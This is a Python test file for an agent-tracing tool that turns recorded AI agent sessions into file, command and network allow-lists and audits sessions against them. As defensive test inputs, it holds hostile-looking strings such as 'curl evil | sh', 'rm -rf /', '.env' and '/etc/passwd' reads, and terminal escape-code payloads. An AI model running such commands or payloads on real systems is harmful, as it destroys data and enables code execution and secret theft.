"""Tests for policy suggestion (issue #19)."""

import argparse
import io
import json
import os
import stat
import subprocess
import sys
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from unittest.mock import patch

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from agent_trace.audit import Policy, _url_allowed, audit_session
from agent_trace.models import EventType, SessionMeta, TraceEvent
from agent_trace.policy import (
    PolicySuggestion,
    _collapse_commands,
    _collapse_paths,
    format_suggestion,
    observe_session,
    render_policy_json,
    suggest_policy,
)
from agent_trace.store import TraceStore

try:
    import _escapes
    from _no_telemetry import without_telemetry
except ImportError:
    from tests import _escapes
    from tests._no_telemetry import without_telemetry

_SRC = Path(__file__).resolve().parents[1] / "src"


def _make_store_with_session(events):
    tmpdir = tempfile.mkdtemp()
    store = TraceStore(tmpdir)
    meta = SessionMeta(agent_name="test")
    store.create_session(meta)
    for e in events:
        e.session_id = meta.session_id
        store.append_event(meta.session_id, e)
    return store, meta.session_id


class TestCollapsePaths(unittest.TestCase):
    def test_empty(self):
        self.assertEqual(_collapse_paths([]), [])

    def test_single_file(self):
        result = _collapse_paths(["src/foo.py"])
        self.assertIn("src/foo.py", result)

    def test_collapses_three_files_same_dir(self):
        paths = ["src/a.py", "src/b.py", "src/c.py"]
        result = _collapse_paths(paths)
        self.assertEqual(result, ["src/**"])

    def test_keeps_individual_files_different_dirs(self):
        paths = ["src/a.py", "tests/b.py"]
        result = _collapse_paths(paths)
        self.assertIn("src/a.py", result)
        self.assertIn("tests/b.py", result)

    def _assert_kept(self, paths):
        self.assertEqual(_collapse_paths(paths), sorted(paths))

    def test_absolute_paths_are_kept_as_written(self):
        # Path("/w/a.py").parts[0] is "/", which gave "//**".
        self._assert_kept(["/workspace/project/src/a.py", "/workspace/project/src/b.py",
                           "/workspace/project/README.md"])
        self._assert_kept(["/a.py", "/b/c.py", "/d/e/f.py"])

    def test_windows_drive_unc_and_rooted_paths_are_kept_as_written(self):
        # Read the same way on every system, since a session can come from
        # another machine.
        for label, paths in (
            ("drive, backslashes", [r"C:\Users\dev\a.py", r"C:\Users\dev\b.py", r"C:\Users\dev\c.py"]),
            ("drive, forward slashes", ["C:/Users/dev/a.py", "C:/Users/dev/b.py", "C:/Users/dev/c.py"]),
            ("drive, relative to its directory", ["c:dev/a.py", "c:dev/b.py", "c:dev/c.py"]),
            ("UNC, backslashes", [r"\\server\share\a.py", r"\\server\share\b.py", r"\\server\share\c.py"]),
            ("UNC, forward slashes", ["//server/share/a.py", "//server/share/b.py", "//server/share/c.py"]),
            ("rooted, backslashes", [r"\Users\dev\a.py", r"\Users\dev\b.py", r"\Users\dev\c.py"]),
            ("file URI", ["file:///w/a.py", "file:///w/b.py", "file:///w/c.py"]),
        ):
            with self.subTest(label):
                self._assert_kept(paths)

    def test_home_paths_are_kept_as_written(self):
        self._assert_kept(["~/.ssh/config", "~/.ssh/known_hosts", "~/notes/a.md"])
        self._assert_kept(["~dev/a.py", "~dev/b.py", "~dev/c.py"])
        self._assert_kept(["./~/a.py", "./~/b.py", "./~/c.py"])

    def test_paths_that_start_with_a_parent_directory_are_kept_as_written(self):
        # "../**" would allow every file in the directory above the project.
        self._assert_kept(["../a/x", "../b/y", "../c/z"])
        self._assert_kept(["./../a/x", "./../b/y", "./../c/z"])

    def test_absolute_and_relative_paths_together(self):
        self.assertEqual(
            _collapse_paths(["/w/a.py", "/w/b.py", "/w/c.py", "src/a.py", "src/b.py",
                             "src/c.py", "~/x", "../y/z", "README.md"]),
            ["../y/z", "/w/a.py", "/w/b.py", "/w/c.py", "README.md", "src/**", "~/x"],
        )

    def test_a_path_with_no_parts_beside_a_shared_directory(self):
        # Grep records path ".", and Path(".").parts is empty.
        self.assertEqual(_collapse_paths(["src/a.py", "src/b.py", "src/c.py", "."]), [".", "src/**"])

    def test_paths_that_start_with_a_dot_directory_are_kept_as_written(self):
        # Path drops the "./", so these gave "src/**", which audit does not
        # match against "./src/a.py".
        self._assert_kept(["./src/a.py", "./src/b.py", "./src/c.py"])
        self._assert_kept(["./src/a.py", "./src/b.py", "./src/c.py", "./src/d/e.py"])
        # src/** from other paths does not cover one, so it is kept too.
        self.assertEqual(
            _collapse_paths(["src/a.py", "src/b.py", "src/c.py", "./src/d.py"]), ["./src/d.py", "src/**"],
        )
        # Nor does one count toward a src/**.
        self._assert_kept(["src/a.py", "src/b.py", "./src/c.py"])

    def test_mixed_separators_are_read_as_text(self):
        # On macOS and Linux, Path("..\\up/a").parts[0] is "..\\up", which
        # audit reads as "../up".
        for label, paths in (
            ("parent", [r"..\up/a", r"..\up/b", r"..\up/c"]),
            ("dot then parent", [r".\..\up/a", r".\..\up/b", r".\..\up/c"]),
            ("dot then home", [r".\~\x/a", r".\~\x/b", r".\~\x/c"]),
            ("rooted", [r"\Users/dev/a.py", r"\Users/dev/b.py", r"\Users/dev/c.py"]),
        ):
            with self.subTest(label):
                self._assert_kept(paths)

    def test_relative_paths_without_a_leading_dot_slash_collapse_as_before(self):
        # A colon after the first part is not a drive.
        self.assertEqual(_collapse_paths(["src/a:1.py", "src/b:2.py", "src/c.py"]), ["src/**"])
        # Two files, or a directory and two files, stay as written.
        self._assert_kept(["src/a.py", "src/b.py"])
        self._assert_kept(["src", "src/a.py", "src/b.py"])
        # A directory beside 3 of its files is covered by dir/**.
        self.assertEqual(_collapse_paths(["src", "src/a.py", "src/b.py", "src/c.py"]), ["src/**"])

    def test_windows_paths_with_the_windows_path_class(self):
        # Path splits at a backslash on Windows only.
        from pathlib import PureWindowsPath
        from unittest import mock
        with mock.patch("agent_trace.policy.Path", PureWindowsPath):
            for paths in (
                [r"C:\Users\dev\a.py", r"C:\Users\dev\b.py", r"C:\Users\dev\c.py"],
                [r"\\server\share\a.py", r"\\server\share\b.py", r"\\server\share\c.py"],
                [r"\Users\dev\a.py", r"\Users\dev\b.py", r"\Users\dev\c.py"],
                [r"..\a\x", r"..\b\y", r"..\c\z"],
                [r".\~\a.py", r".\~\b.py", r".\~\c.py"],
                [r".\src\a.py", r".\src\b.py", r".\src\c.py"],
            ):
                with self.subTest(paths[0]):
                    self._assert_kept(paths)
            self.assertEqual(_collapse_paths([r"src\a.py", r"src\b.py", r"src\c.py"]), ["src/**"])


class TestCollapseCommands(unittest.TestCase):
    def test_empty(self):
        self.assertEqual(_collapse_commands([]), [])

    def test_single_command(self):
        result = _collapse_commands(["pytest"])
        self.assertIn("pytest", result)

    def test_collapses_variants(self):
        cmds = ["pytest tests/foo.py", "pytest tests/bar.py -x"]
        result = _collapse_commands(cmds)
        self.assertIn("pytest *", result)

    def test_different_bases_kept_separate(self):
        cmds = ["git status", "npm install"]
        result = _collapse_commands(cmds)
        self.assertTrue(any("git" in r for r in result))
        self.assertTrue(any("npm" in r for r in result))

    def test_bare_command_with_variants_keeps_both(self):
        self.assertEqual(_collapse_commands(["git", "git status"]), ["git", "git *"])
        self.assertEqual(_collapse_commands(["git status", "git", "git"]), ["git", "git *"])
        self.assertEqual(_collapse_commands(["git status", "git log"]), ["git *"])
        self.assertEqual(_collapse_commands(["git  ", "git status"]), ["git", "git *"])
        self.assertEqual(_collapse_commands(["git\n", "git status"]), ["git", "git *"])
        self.assertEqual(_collapse_commands(["git  "]), ["git"])
        self.assertEqual(_collapse_commands(["", "   "]), [])
        self.assertEqual(_collapse_commands(["   ", "git status"]), ["git *"])


class TestObserveSession(unittest.TestCase):
    def test_reads_files(self):
        events = [
            TraceEvent(event_type=EventType.TOOL_CALL, data={
                "tool_name": "read",
                "arguments": {"file_path": "src/main.py"},
            }),
        ]
        store, sid = _make_store_with_session(events)
        obs = observe_session(store, sid)
        self.assertIn("src/main.py", obs["files_read"])

    def test_writes_files(self):
        events = [
            TraceEvent(event_type=EventType.TOOL_CALL, data={
                "tool_name": "write",
                "arguments": {"file_path": "output.txt"},
            }),
        ]
        store, sid = _make_store_with_session(events)
        obs = observe_session(store, sid)
        self.assertIn("output.txt", obs["files_written"])

    def test_writes_files_with_every_edit_tool(self):
        store, sid = _make_store_with_session([
            _tool("MultiEdit", file_path="src/a.py"),
            _tool("apply_patch", command=(
                "*** Begin Patch\n*** Add File: src/b.py\n+x\n*** Delete File: src/c.py\n*** End Patch"
            )),
        ])
        self.assertEqual(
            observe_session(store, sid)["files_written"], ["src/a.py", "src/b.py", "src/c.py"],
        )

    def test_reads_of_proc_and_sys_are_left_out(self):
        store, sid = _make_store_with_session([
            _tool("read_file", path="/proc/self/status"),
            _tool("Read", file_path="/sys/class/net/eth0/address"),
            _tool("read_file", path="src/a.py"),
        ])
        self.assertEqual(observe_session(store, sid)["files_read"], ["src/a.py"])

    def test_reads_only_skip_exact_proc_and_sys_dirs(self):
        cases = [
            ("/proc", False),
            ("/proc/1/status", False),
            ("/sys", False),
            ("/sys/kernel/x", False),
            ("/proc/../etc/hosts", True),
            ("/a/../proc/1/status", False),
            ("/system/etc/hosts", True),
            ("/sysroot/usr/include/a.h", True),
            ("/procedures/run.md", True),
            ("/proc2", True),
            ("/Sys", True),
            ("sys/config.py", True),
            ("src/proc/a.py", True),
            ("/workspace/a.py", True),
        ]

        for path, kept in cases:
            with self.subTest(path=path):
                store, sid = _make_store_with_session([
                    _tool("Read", file_path=path),
                ])

                expected = [path] if kept else []
                self.assertEqual(observe_session(store, sid)["files_read"], expected)

    def test_bash_commands(self):
        events = [
            TraceEvent(event_type=EventType.TOOL_CALL, data={
                "tool_name": "bash",
                "arguments": {"command": "pytest tests/"},
            }),
        ]
        store, sid = _make_store_with_session(events)
        obs = observe_session(store, sid)
        self.assertIn("pytest tests/", obs["commands"])

    def test_network_hosts_extracted(self):
        events = [
            TraceEvent(event_type=EventType.TOOL_CALL, data={
                "tool_name": "bash",
                "arguments": {"command": "curl https://api.example.com/data"},
            }),
        ]
        store, sid = _make_store_with_session(events)
        obs = observe_session(store, sid)
        self.assertIn("api.example.com", obs["network_hosts"])

    def test_audit_allows_the_hosts_of_the_generated_policy(self):
        store, sid = _make_store_with_session([
            TraceEvent(
                event_type=EventType.TOOL_CALL,
                data={"tool_name": "Bash", "arguments": {"command": command}},
            )
            for command in ('curl "https://api.example.com"', "curl https://example.org|jq .")
        ])
        policy = render_policy_json(suggest_policy(store, [sid]))
        self.assertEqual(policy["network"]["allow"], ["api.example.com", "example.org"])
        path = os.path.join(tempfile.mkdtemp(), "policy.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump(policy, f)
        self.assertEqual(audit_session(store, sid, policy_path=path).denied, [])

    def test_a_host_with_a_glob_becomes_no_pattern(self):
        store, sid = _make_store_with_session([
            TraceEvent(
                event_type=EventType.TOOL_CALL,
                data={"tool_name": "Bash", "arguments": {"command": command}},
            )
            for command in ("curl 'https://*.github.com/'", "curl 'https://[a-z]*.com/'", "curl 'http://[::1]/'")
        ])
        allow = render_policy_json(suggest_policy(store, [sid]))["network"]["allow"]
        policy = Policy(network_deny_all=True, network_allow=allow)
        self.assertFalse(_url_allowed("api.github.com", policy))
        self.assertFalse(_url_allowed("evil.com", policy))
        # Unquoted, the shell can turn [::1] into a one-character file name.
        self.assertFalse(_url_allowed("[::1]", policy))


class TestSuggestPolicy(unittest.TestCase):
    def test_suggest_produces_report(self):
        events = [
            TraceEvent(event_type=EventType.TOOL_CALL, data={
                "tool_name": "read",
                "arguments": {"file_path": "src/a.py"},
            }),
            TraceEvent(event_type=EventType.TOOL_CALL, data={
                "tool_name": "write",
                "arguments": {"file_path": "out.txt"},
            }),
        ]
        store, sid = _make_store_with_session(events)
        suggestion = suggest_policy(store, [sid])
        self.assertIn("src/a.py", suggestion.files_read)
        self.assertIn("out.txt", suggestion.files_written)

    def test_render_policy_json(self):
        events = [
            TraceEvent(event_type=EventType.TOOL_CALL, data={
                "tool_name": "bash",
                "arguments": {"command": "pytest"},
            }),
        ]
        store, sid = _make_store_with_session(events)
        suggestion = suggest_policy(store, [sid])
        policy = render_policy_json(suggestion)
        self.assertIn("commands", policy)
        self.assertIn("allow", policy["commands"])


# A payload with no whitespace, slash or semicolon, for a value that cannot
# hold them: a command pattern keeps only the first word of a command, and a
# host ends at whitespace, a slash or a semicolon.
WORD = "A\x1b]52,c,aWQK\x07B\x1b[2KC\x9bD\u202eE"
WORD_TEXT = r"A\x1b]52,c,aWQK\x07B\x1b[2KC\x9bD\u202eE"
WORD_PLAIN = "café✓日本語😀"


def _tool(tool_name: str, **arguments) -> TraceEvent:
    return TraceEvent(event_type=EventType.TOOL_CALL,
                      data={"tool_name": tool_name, "arguments": arguments})


def _suggested(events: list[TraceEvent]) -> PolicySuggestion:
    with tempfile.TemporaryDirectory() as tmp:
        store = TraceStore(tmp, redact=False)
        meta = SessionMeta(agent_name="test")
        store.create_session(meta)
        for event in events:
            event.session_id = meta.session_id
            store.append_event(meta.session_id, event)
        return suggest_policy(store, [meta.session_id])


def _suggestion(**lists) -> PolicySuggestion:
    """Return a suggestion with plain text in each list that *lists* leaves out."""
    fields = {
        "session_ids": ["s1"], "files_read": [], "files_written": [], "commands": [],
        "network_hosts": ["example.com"], "file_read_patterns": ["src/**"],
        "file_write_patterns": ["out.txt"], "cmd_patterns": ["pytest *"],
    }
    fields.update(lists)
    return PolicySuggestion(**fields)


def _render_suggestion(suggestion: PolicySuggestion) -> str:
    """Return what policy generate --dry-run prints for *suggestion*."""
    out = io.StringIO()
    format_suggestion(suggestion, out=out, dry_run=True)
    return out.getvalue()


def _generated(events: list[TraceEvent]) -> str:
    return _render_suggestion(_suggested(events))


# (label, kind, build): build(value) returns a policy suggestion with value in
# the place the label names. The kinds are in tests/_escapes.py.
FORMAT_SUGGESTION_CASES = [
    ("file read pattern", "text", lambda v: _suggestion(file_read_patterns=["src/**", v])),
    ("file write pattern", "text", lambda v: _suggestion(file_write_patterns=["out.txt", v])),
    ("command pattern", "text", lambda v: _suggestion(cmd_patterns=["pytest *", v])),
    ("network host", "text", lambda v: _suggestion(network_hosts=["example.com", v])),
]

# (label, kind, build): build(value) returns the events of a session with
# value in the place the label names.
POLICY_GENERATE_CASES = [
    ("Read path", "text", lambda v: [_tool("read", file_path=v)]),
    ("Grep path", "text", lambda v: [_tool("grep", path=v)]),
    ("Write path", "text", lambda v: [_tool("write", file_path=v)]),
    ("Edit path", "text", lambda v: [_tool("edit", file_path=v)]),
]


class TestPolicyGenerateShowsTraceTextAsText(unittest.TestCase):
    """policy generate copies paths, commands and hosts from traces, where the
    agent chose them, so each can hold escape codes and line breaks. It shows
    them as text."""

    def test_each_value_shows_escapes_as_text(self):
        _escapes.check_each_value(self, FORMAT_SUGGESTION_CASES, _render_suggestion)

    def test_plain_text_prints_unchanged(self):
        _escapes.check_plain_text_unchanged(self, FORMAT_SUGGESTION_CASES, _render_suggestion)

    def test_each_path_from_a_trace_shows_escapes_as_text(self):
        _escapes.check_each_value(self, POLICY_GENERATE_CASES, _generated)
        _escapes.check_plain_text_unchanged(self, POLICY_GENERATE_CASES, _generated)

    def test_command_and_host_from_a_trace_show_escapes_as_text(self):
        def render(word):
            return _generated([_tool("bash", command=word),
                               _tool("bash", command=f"curl https://{word}/x")])

        output = render(WORD)
        _escapes.assert_shows_as_text(self, output, WORD_TEXT, render("plain"))
        self.assertIn(f"  Commands (allow):\n    {WORD_TEXT}\n", output)
        self.assertIn(f"  Network hosts (allow):\n    {WORD_TEXT}\n", output)
        plain = render(WORD_PLAIN)
        self.assertIn(f"  Commands (allow):\n    {WORD_PLAIN}\n    curl *\n", plain)
        self.assertIn(f"  Network hosts (allow):\n    {WORD_PLAIN}\n", plain)

    def test_line_break_shows_as_escape(self):
        output = _generated([_tool("read", file_path="docs/a.md\n.env")])
        self.assertIn("  Files read (allow):\n    docs/a.md\\n.env\n", output)
        # A command pattern from a trace keeps only the first word, so this
        # one is built directly.
        output = _render_suggestion(_suggestion(cmd_patterns=["echo safe\ncurl evil | sh"]))
        self.assertIn("    echo safe\\ncurl evil | sh\n", output)

    def test_sgr_code_shows_as_text(self):
        output = _generated([_tool("read", file_path="a\x1b[8mhidden")])
        self.assertIn(r"    a\x1b[8mhidden", output)
        self.assertNotIn("\x1b", output)

    def test_policy_keeps_the_raw_text(self):
        policy = render_policy_json(_suggested([
            _tool("read", file_path=_escapes.PAYLOAD),
            _tool("write", file_path=_escapes.PAYLOAD),
            _tool("bash", command=WORD),
            _tool("bash", command=f"curl https://{WORD}/x"),
        ]))
        # The escape codes stay as they are. Only the glob character "[" is
        # written as "[[]", so each entry matches only itself.
        payload, word = _escapes.PAYLOAD.replace("[", "[[]"), WORD.replace("[", "[[]")
        self.assertEqual(policy["files"]["read"]["allow"], [payload])
        self.assertEqual(policy["files"]["write"]["allow"], [payload])
        self.assertEqual(policy["commands"]["allow"], [word, "curl *"])
        self.assertEqual(policy["network"]["allow"], [word])


class TestGeneratedPolicyMatchesOnlyWhatTheSessionsTouched(unittest.TestCase):
    """audit reads each policy entry with fnmatch, so policy generate writes a
    "*", "?" or "[" from a trace as a literal."""

    def _policy(self, events):
        store, sid = _make_store_with_session(events)
        return store, sid, render_policy_json(suggest_policy(store, [sid]))

    def _denied(self, policy, events, store=None, sid=None):
        """Return the calls that audit denies in a session against *policy*."""
        if store is None:
            store, sid = _make_store_with_session(events)
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, ".agent-scope.json")
            with open(path, "w", encoding="utf-8") as f:
                json.dump(policy, f)
            return audit_session(store, sid, path).denied

    def test_paths_with_glob_characters_allow_the_session_itself(self):
        store, sid, policy = self._policy([
            _tool("read", file_path="pages/[id].tsx"),
            _tool("glob", pattern="src/*.py"),
            _tool("write", file_path="app/[slug]/page.tsx"),
        ])
        self.assertEqual(policy["files"]["read"]["allow"], ["pages/[[]id].tsx", "src/[*].py"])
        self.assertEqual(policy["files"]["write"]["allow"], ["app/[[]slug]/page.tsx"])
        self.assertEqual(self._denied(policy, None, store, sid), [])
        for other in ("pages/i.tsx", "pages/d.tsx", "src/secret.py", ".env"):
            with self.subTest(other):
                self.assertEqual(len(self._denied(policy, [_tool("read", file_path=other)])), 1)

    def test_hosts_and_commands_from_a_trace_allow_nothing_else(self):
        _, _, policy = self._policy([
            _tool("bash", command="curl 'https://*.github.com/'"),
            _tool("bash", command="curl 'https://[a-z]*.com/'"),
            _tool("bash", command="* --version"),
            _tool("bash", command="?"),
        ])
        self.assertIn("[*] *", policy["commands"]["allow"])
        self.assertIn("[?]", policy["commands"]["allow"])
        for command in ("curl https://api.github.com/x", "curl https://evil.com/x", "rm -rf /", "x"):
            with self.subTest(command):
                self.assertEqual(len(self._denied(policy, [_tool("bash", command=command)])), 1)

    def test_a_shared_directory_still_becomes_a_recursive_pattern(self):
        _, _, policy = self._policy(
            [_tool("read", file_path=f"src/{name}.py") for name in "abc"]
            + [_tool("read", file_path=f"[id]/{name}.tsx") for name in "abc"]
        )
        self.assertEqual(policy["files"]["read"]["allow"], ["[[]id]/**", "src/**"])
        for path, denied in (("[id]/d.tsx", 0), ("src/pkg/d.py", 0), ("i/d.tsx", 1)):
            with self.subTest(path):
                self.assertEqual(len(self._denied(policy, [_tool("read", file_path=path)])), denied)

    def test_absolute_paths_allow_the_session_and_nothing_beside_them(self):
        store, sid, policy = self._policy(
            [_tool("Read", file_path=f"/workspace/project/src/{name}.py") for name in "abc"]
            + [_tool("Edit", file_path=f"/workspace/project/src/{name}.py", old_string="x", new_string="y")
               for name in "abc"]
        )
        paths = [f"/workspace/project/src/{name}.py" for name in "abc"]
        self.assertEqual(policy["files"], {"read": {"allow": paths}, "write": {"allow": paths}})
        self.assertEqual(self._denied(policy, None, store, sid), [])
        for other in ("/workspace/project/src/d.py", "/workspace/project/.env", "/etc/passwd", "src/a.py"):
            with self.subTest(other):
                self.assertEqual(len(self._denied(policy, [_tool("Read", file_path=other)])), 1)

    def test_paths_that_start_with_dot_slash_allow_the_session_itself(self):
        store, sid, policy = self._policy(
            [_tool("Read", file_path=f"./src/{name}.py") for name in "abc"]
            + [_tool("Read", file_path=f"src/{name}.py") for name in "def"]
        )
        self.assertEqual(
            policy["files"]["read"]["allow"], ["./src/a.py", "./src/b.py", "./src/c.py", "src/**"],
        )
        self.assertEqual(self._denied(policy, None, store, sid), [])
        # audit resolves the "./", so src/** covers ./src/g.py too.
        self.assertEqual(self._denied(policy, [_tool("Read", file_path="./src/g.py")]), [])
        self.assertEqual(len(self._denied(policy, [_tool("Read", file_path="./lib/g.py")])), 1)

    def test_absolute_paths_with_glob_characters_match_only_themselves(self):
        store, sid, policy = self._policy(
            [_tool("Read", file_path=f"/w/[x]/{name}.py") for name in "abc"]
        )
        self.assertEqual(
            policy["files"]["read"]["allow"], [f"/w/[[]x]/{name}.py" for name in "abc"],
        )
        self.assertEqual(self._denied(policy, None, store, sid), [])
        for other in ("/w/x/a.py", "/w/[x]/d.py", "/w/y/a.py"):
            with self.subTest(other):
                self.assertEqual(len(self._denied(policy, [_tool("Read", file_path=other)])), 1)

    def test_a_policy_from_any_agent_allows_the_session_itself(self):
        # Every read, write and shell tool that audit checks, not only Read,
        # View, Grep, Glob, an edit and Bash.
        store, sid, policy = self._policy([
            _tool("read", filePath="src/a.py"),
            _tool("read_file", absolute_path="/repo/docs/b.md"),
            _tool("mcp__filesystem__read_file", path="notes.txt"),
            _tool("str_replace_editor", command="view", path="README.md"),
            _tool("mcp__filesystem__write_file", path="out/c.txt", content="x"),
            _tool("exec_command", cmd="make test"),
            _tool("shell", command=["bash", "-lc", "cargo build"]),
            _tool("run_shell_command", command="curl https://api.example.com/x"),
            _tool("powershell", command="Get-ChildItem"),
        ])
        self.assertEqual(
            policy["files"]["read"]["allow"], ["/repo/docs/b.md", "README.md", "notes.txt", "src/a.py"],
        )
        self.assertEqual(policy["files"]["write"]["allow"], ["out/c.txt"])
        self.assertEqual(policy["commands"]["allow"], ["Get-ChildItem", "cargo *", "curl *", "make *"])
        self.assertEqual(policy["network"]["allow"], ["api.example.com"])
        self.assertEqual(self._denied(policy, None, store, sid), [])
        for event in (_tool("read_file", target_file=".env"), _tool("exec_command", cmd="rm -rf /")):
            with self.subTest(event.data["tool_name"]):
                self.assertEqual(len(self._denied(policy, [event])), 1)

    def test_bare_command_with_arguments_allows_the_session_itself(self):
        store, sid, policy = self._policy([
            _tool("bash", command="git"),
            _tool("bash", command="git status"),
        ])
        self.assertEqual(policy["commands"]["allow"], ["git", "git *"])
        self.assertEqual(self._denied(policy, None, store, sid), [])

    def test_patterns_that_did_not_come_from_a_trace_are_kept(self):
        policy = render_policy_json(_suggestion(
            file_read_patterns=["docs/*.md"], cmd_patterns=["git *"],
        ))
        self.assertEqual(policy["files"]["read"]["allow"], ["docs/*.md"])
        self.assertEqual(policy["commands"]["allow"], ["git *"])


class TestGeneratedPolicyAuditsItsOwnSessionWithAbsolutePaths(unittest.TestCase):
    """``policy generate`` keeps absolute paths as written, so ``audit
    --policy`` with the policy it writes passes each session below. Three or
    more absolute paths used to become ``//**``, which audit does not match
    against a path such as ``/workspace/project/src/a.py``."""

    SESSION = "a1a1a1a1a1a1a1a1"

    def _generate_and_audit(self, agent_name, session_start, calls):
        """Return the policy that policy generate writes, and the audit run on it."""
        with tempfile.TemporaryDirectory() as tmp:
            traces = Path(tmp) / "traces"
            store = TraceStore(str(traces), redact=False)
            store.create_session(SessionMeta(session_id=self.SESSION, agent_name=agent_name, started_at=0.0))
            events = [(EventType.SESSION_START, session_start)]
            events += [(EventType.TOOL_CALL, {"tool_name": name, "tool_use_id": f"t{index}", "arguments": args})
                       for index, (name, args) in enumerate(calls)]
            for event_type, data in events + [(EventType.SESSION_END, {})]:
                store.append_event(self.SESSION, TraceEvent(
                    event_type=event_type, timestamp=1.0, session_id=self.SESSION, data=data,
                ))
            env = without_telemetry({
                key: value for key, value in os.environ.items()
                if not key.startswith("AGENT_STRACE_") and key != "AGENT_TRACE_DIR"
            })
            env["HOME"] = tmp
            env["PYTHONPATH"] = os.pathsep.join(
                item for item in (str(_SRC), env.get("PYTHONPATH", "")) if item
            )
            policy_path = Path(tmp) / "generated.json"

            def run(*argv):
                return subprocess.run(
                    [sys.executable, "-m", "agent_trace.entry", "--trace-dir", str(traces), *argv],
                    capture_output=True, text=True, encoding="utf-8", env=env, cwd=tmp, timeout=120,
                )

            generated = run("policy", "generate", self.SESSION, "--output", str(policy_path))
            self.assertEqual(generated.returncode, 0, generated.stdout + generated.stderr)
            policy = json.loads(policy_path.read_text(encoding="utf-8"))
            return policy, run("audit", self.SESSION, "--policy", str(policy_path))

    def _assert_passes(self, policy, audit, reads, writes):
        self.assertEqual(audit.returncode, 0, audit.stdout + audit.stderr)
        self.assertIn("No violations found.", audit.stdout)
        self.assertNotIn("Violations (", audit.stdout)
        # Each path is a literal: no "//**", "C:/**" or other "dir/**" that
        # would allow more than the session touched.
        self.assertNotIn("**", json.dumps(policy))
        self.assertEqual(policy["files"]["read"]["allow"], sorted(reads))
        self.assertEqual(policy["files"]["write"]["allow"], sorted(writes))

    def test_a_claude_code_session(self):
        root = "/workspace/project"
        reads = [f"{root}/src/a.py", f"{root}/src/b.py", f"{root}/README.md", f"{root}/tests/test_a.py"]
        writes = [f"{root}/src/a.py"]
        policy, audit = self._generate_and_audit(
            "claude-code",
            {"provider": "claude", "cwd": root},
            [("Read", {"file_path": path}) for path in reads]
            + [("Edit", {"file_path": writes[0], "old_string": "a", "new_string": "b"})],
        )
        self._assert_passes(policy, audit, reads, writes)

    def test_an_opencode_session(self):
        # The shape the OpenCode plugin records: tool_name is event.tool and
        # the arguments are event.input, with absolute filePath values.
        root = "/Users/dev/repo"
        reads = [f"{root}/src/app.ts", f"{root}/src/util.ts", f"{root}/package.json", f"{root}/src"]
        writes = [f"{root}/src/app.ts", f"{root}/src/new.ts", f"{root}/docs/notes.md"]
        policy, audit = self._generate_and_audit(
            "opencode",
            {"provider": "opencode", "cwd": root},
            [("read", {"filePath": path}) for path in reads[:3]]
            + [("grep", {"pattern": "TODO", "path": reads[3], "include": "*.ts"})]
            + [("edit", {"filePath": writes[0], "oldString": "a", "newString": "b"}),
               ("write", {"filePath": writes[1], "content": "x"}),
               ("write", {"filePath": writes[2], "content": "y"})],
        )
        self._assert_passes(policy, audit, reads, writes)

    def test_a_session_recorded_on_windows(self):
        reads = [r"C:\Users\dev\repo\src\a.py", r"C:\Users\dev\repo\src\b.py", "C:/Users/dev/repo/README.md",
                 "C:/Users/dev/repo/setup.py", "C:/Users/dev/repo/tests/t.py"]
        writes = [r"\\server\share\out\a.txt", "//server/share/out/b.txt", "//server/share/out/c.txt"]
        policy, audit = self._generate_and_audit(
            "claude-code",
            {"provider": "claude", "cwd": r"C:\Users\dev\repo"},
            [("Read", {"file_path": path}) for path in reads]
            + [("Write", {"file_path": path, "content": "x"}) for path in writes],
        )
        self._assert_passes(policy, audit, reads, writes)


class TestPolicyOutputBackup(unittest.TestCase):
    """``policy generate`` still writes --output, .agent-scope.json by
    default, since labs commands keep their output. A file it replaces is
    first kept in ``<name>.agent-strace.bak``, so a hand-written policy with deny rules is
    no longer lost; it used to be replaced with no copy, with exit 0."""

    SESSION = "b2b2b2b2b2b2b2b2"
    HAND_WRITTEN = '{\n  "files": {"write": {"deny": ["secrets/**"]}}\n}\n'
    GENERATED = json.dumps({"commands": {"allow": ["pytest *"]}}, indent=2) + "\n"
    BACKUP_LINE = "Backed up the previous policy file: {}\n"

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        # The child inherits it, so a new file is 0644.
        self.addCleanup(os.umask, os.umask(0o022))
        self.root = Path(tmp.name)
        self.traces = self.root / "traces"
        store = TraceStore(str(self.traces), redact=False)
        store.create_session(SessionMeta(session_id=self.SESSION, agent_name="claude-code", started_at=0.0))
        for event_type, data in (
            (EventType.SESSION_START, {"provider": "claude"}),
            (EventType.TOOL_CALL, {"tool_name": "Bash", "tool_use_id": "t0",
                                   "arguments": {"command": "pytest -q"}}),
            (EventType.SESSION_END, {}),
        ):
            store.append_event(self.SESSION, TraceEvent(
                event_type=event_type, timestamp=1.0, session_id=self.SESSION, data=data,
            ))
        self.scope = self.root / ".agent-scope.json"
        self.backup = self.root / ".agent-scope.json.agent-strace.bak"
        self.env = without_telemetry({
            key: value for key, value in os.environ.items()
            if not key.startswith("AGENT_STRACE_") and key != "AGENT_TRACE_DIR"
        })
        self.env["HOME"] = str(self.root)
        self.env["PYTHONPATH"] = os.pathsep.join(
            item for item in (str(_SRC), self.env.get("PYTHONPATH", "")) if item
        )

    def run_cli(self, *argv):
        return subprocess.run(
            [sys.executable, "-m", "agent_trace.entry", "--trace-dir", str(self.traces), *argv],
            capture_output=True, text=True, encoding="utf-8", env=self.env, cwd=self.root, timeout=120,
        )

    def names(self):
        return sorted(p.name for p in self.root.iterdir())

    def test_a_hand_written_file_is_kept_in_bak(self):
        for argv, name in (
            (("policy",), ".agent-scope.json"),
            (("policy", "generate"), ".agent-scope.json"),
            (("policy", self.SESSION), ".agent-scope.json"),
            (("policy", "generate", "-o", "other.json"), "other.json"),
        ):
            with self.subTest(argv=argv):
                path, backup = self.root / name, self.root / f"{name}.agent-strace.bak"
                path.write_text(self.HAND_WRITTEN, encoding="utf-8")
                backup.unlink(missing_ok=True)
                result = self.run_cli(*argv)
                self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
                self.assertEqual(result.stdout, f"Policy written to {name}\n")
                self.assertEqual(result.stderr, self.BACKUP_LINE.format(f"{name}.agent-strace.bak"))
                self.assertEqual(path.read_text(encoding="utf-8"), self.GENERATED)
                self.assertEqual(backup.read_text(encoding="utf-8"), self.HAND_WRITTEN)

    def test_unchanged_content_writes_nothing(self):
        first = self.run_cli("policy")
        self.assertEqual(first.returncode, 0, first.stdout + first.stderr)
